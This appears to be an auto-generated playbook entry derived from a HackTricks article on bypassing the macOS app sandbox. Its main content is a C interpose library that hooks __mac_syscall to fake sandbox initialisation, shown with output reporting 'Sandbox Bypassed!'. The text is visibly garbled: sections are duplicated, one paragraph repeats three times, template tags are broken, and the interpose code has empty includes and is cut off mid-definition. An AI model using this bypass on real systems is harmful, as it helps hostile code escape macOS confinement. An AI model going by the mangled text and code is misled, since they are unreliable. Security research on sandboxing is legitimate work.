# macOS Sandbox Debug & Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FFBFF6A7DF6050BB`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sandbox/macos-sandbox-debug-and-bypass/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sandbox/macos-sandbox-debug-and-bypass/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Image from http://newosxbook.com/files/HITSB.pdf In the previous image it's possible to observe how the sandbox will be loaded when an application with the entitlement com.apple.security.app-sandbox is run. The compiler will link /usr/lib/libSystem.B.dylib to the binary. Then, libSystem.B will be calling other several functions until the xpc_pipe_routine sends the entitlements of the app to securityd. Securityd checks if the process should be quarantine inside the Sandbox, and if so, it will be quarentine.\ Finally, the sandbox will be activated will a call to sandbox_ms which will call mac_syscall.

## Concept

Image from http://newosxbook.com/files/HITSB.pdf In the previous image it's possible to observe how the sandbox will be loaded when an application with the entitlement com.apple.security.app-sandbox is run. The compiler will link /usr/lib/libSystem.B.dylib to the binary. Then, libSystem.B will be calling other several functions until the xpc_pipe_routine sends the entitlements of the app to securityd. Securityd checks if the process should be quarantine inside the Sandbox, and if so, it will be quarentine.\ Finally, the sandbox will be activated will a call to sandbox_ms which will call mac_syscall.

## Objective

Reproduce the documented solution for macOS Sandbox Debug & Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Shellcodes
- Entitlements
- Interpost `__mac_syscall` to prevent the Sandbox
- Debug & bypass Sandbox with lldb

## Tools

file

## Phases

### exploitation: Shellcodes

Note that even shellcodes in ARM64 needs to be linked in libSystem.dylib:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### analysis: Entitlements

Note that even if some actions might be allowed by at he sandbox if an application has an specific entitlement, like in:

**Expected:** (when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]

### analysis: Interpost `__mac_syscall` to prevent the Sandbox

{% code title="interpose.c" %}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

**Expected:** // gcc -dynamiclib interpose.c -o interpose.dylib

#include 
#include 

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall

### exploitation: Debug & bypass Sandbox with lldb

Let's compile an application that should be sandboxed: {% tabs %} {% tab title="sand.c" %} {% tab title="entitlements.xml" %} {% tab title="Info.plist" %} {% endtabs %} Then compile the app: {% code overflow="wrap" %} {% hint style="danger" %} The app will try to read the file ~/Desktop/del.txt, which the Sandbox won't allow.\ Create a file in there as once the Sandbox is bypassed, it will be able to read it: Let's debug the application to see when is the Sandbox loaded: {% hint style="warning"

```c
#include 
int main() {
    system("cat ~/Desktop/del.txt");
}
```

### exploitation: Debug & bypass Sandbox with lldb (command 2)

Let's compile an application that should be sandboxed: {% tabs %} {% tab title="sand.c" %} {% tab title="entitlements.xml" %} {% tab title="Info.plist" %} {% endtabs %} Then compile the app: {% code overflow="wrap" %} {% hint style="danger" %} The app will try to read the file ~/Desktop/del.txt, which the Sandbox won't allow.\ Create a file in there as once the Sandbox is bypassed, it will be able to read it: Let's debug the application to see when is the Sandbox loaded: {% hint style="warning"

Documented artifact:
 

com.apple.security.app-sandbox

### exploitation: Debug & bypass Sandbox with lldb (command 3)

Let's compile an application that should be sandboxed: {% tabs %} {% tab title="sand.c" %} {% tab title="entitlements.xml" %} {% tab title="Info.plist" %} {% endtabs %} Then compile the app: {% code overflow="wrap" %} {% hint style="danger" %} The app will try to read the file ~/Desktop/del.txt, which the Sandbox won't allow.\ Create a file in there as once the Sandbox is bypassed, it will be able to read it: Let's debug the application to see when is the Sandbox loaded: {% hint style="warning"

Documented artifact:

    CFBundleIdentifier
    xyz.hacktricks.sandbox
    CFBundleName
    Sandbox

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sandbox/macos-sandbox-debug-and-bypass/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sandbox/macos-sandbox-debug-and-bypass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
